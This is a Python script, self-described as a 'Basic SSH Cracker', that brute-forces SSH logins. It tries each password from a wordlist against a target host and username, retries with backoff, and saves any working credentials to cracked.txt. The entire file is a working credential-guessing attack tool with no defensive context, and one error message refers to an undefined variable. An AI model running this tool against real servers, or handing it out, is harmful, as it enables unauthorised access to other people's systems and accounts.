import paramiko
import socket
import time
import argparse
from colorama import Fore, init # Of no use in non-Windows OS

init()

def is_ssh_open(hostname, username, password, port=22, timeout=5, retries=3):
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    for attempt in range(retries):
        try:
            ssh.connect(hostname=hostname, port=port, username=username, password=password, timeout=timeout)
            ssh.close()
            return True
        except paramiko.AuthenticationException:
            return False
        except (socket.error, paramiko.SSHException) as e:
            if attempt < retries - 1:
                wait_time = 2 ** attempt # exponential backoff
                time.sleep(wait_time)
                continue
            return False
        except Exception as e:
            print(f"{Fore.RED}Error: Got an unexpected error: {e}{Fore.RESET}")
            return False
        finally:
            ssh.close()
    return False

def load_passwords(password_file):
    try:
        with open(password_file, 'r', encoding='latin-1', errors='ignore') as f:
            passwords = [line.strip() for line in f if line.strip()]
        return passwords
    except FileNotFoundError:
        print(f"{Fore.RED}Password file not found: {passlist_file}{Fore.RESET}")
        return []
    except Exception as e:
        print(f"{Fore.RED}Unexpected error reading password file: {e}{Fore.RESET}")
        return []

def save_credentials(hostname, username, password, output_file="cracked.txt"):
    try:
        with open(output_file, 'a') as f:
            f.write(f"{hostname}|{username}|{password}\n")
        print(f"{Fore.CYAN}Credentials saved to {output_file}{Fore.RESET}\n")
    except Exception as e:
        print(f"{Fore.RED}Unexpected error saving credentials: {e}{Fore.RESET}")

def main():
    parser = argparse.ArgumentParser(description="Basic SSH Cracker")
    parser.add_argument("host", help="Target SSH server hostname or IP")
    parser.add_argument("-u", "--username", required=True, help="Username to test on")
    parser.add_argument("-P", "--passlist", required=True, help="Password list file")
    parser.add_argument("-p", "--port", type=int, default=22, help="SSH port")
    parser.add_argument("-t", "--timeout", type=int, default=5, help="Connection timeout in seconds")
    parser.add_argument("-o", "--output", default="cracked.txt", help="Output file to save the credentials to")

    args = parser.parse_args()

    print(f"{Fore.YELLOW}SSH Cracker - Basic Version")
    print(f"Target: {args.host}:{args.port}")
    print(f"Username: {args.username}")
    print(f"Loading password list...{Fore.RESET}")

    passwords = load_passwords(args.passlist)
    if not passwords:
        print(f"{Fore.RED}No passwords loaded! Exiting.{Fore.RESET}")
        return

    print(f"{Fore.YELLOW}Loaded {len(passwords)} passwords")
    print(f"Starting brute force attack...{Fore.RESET}\n")

    attempt_count = 0
    start_time = time.time()

    for password in passwords:
        attempt_count += 1
        print(f"{Fore.BLUE}[{attempt_count}/{len(passwords)}] Testing: {args.username}:{password}{Fore.RESET}", end='\r')

        if is_ssh_open(args.host, args.username, password, args.port, args.timeout):
            elapsed_time = time.time() - start_time
            print(f"\n{Fore.GREEN}SUCCESS! Credentials found:")
            print(f"    Username: {args.username}")
            print(f"    Password: {password}")
            print(f"    Time elapsed: {elapsed_time:.2f} seconds{Fore.RESET}")
            save_credentials(args.host, args.username, password, args.output)
            return

    elapsed = time.time() - start_time
    print(f"\n{Fore.RED}Attack completed. No valid credentials found.{Fore.RESET}")
    print(f"{Fore.YELLOW}Tested {attempt_count} passwords in {elapsed:.2f} seconds{Fore.RESET}")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Fore.RED}Attack interrupted! Exiting.{Fore.RESET}")
    except Exception as e:
        print(f"\n{Fore.RED}Unexpected error: {e}{Fore.RESET}")

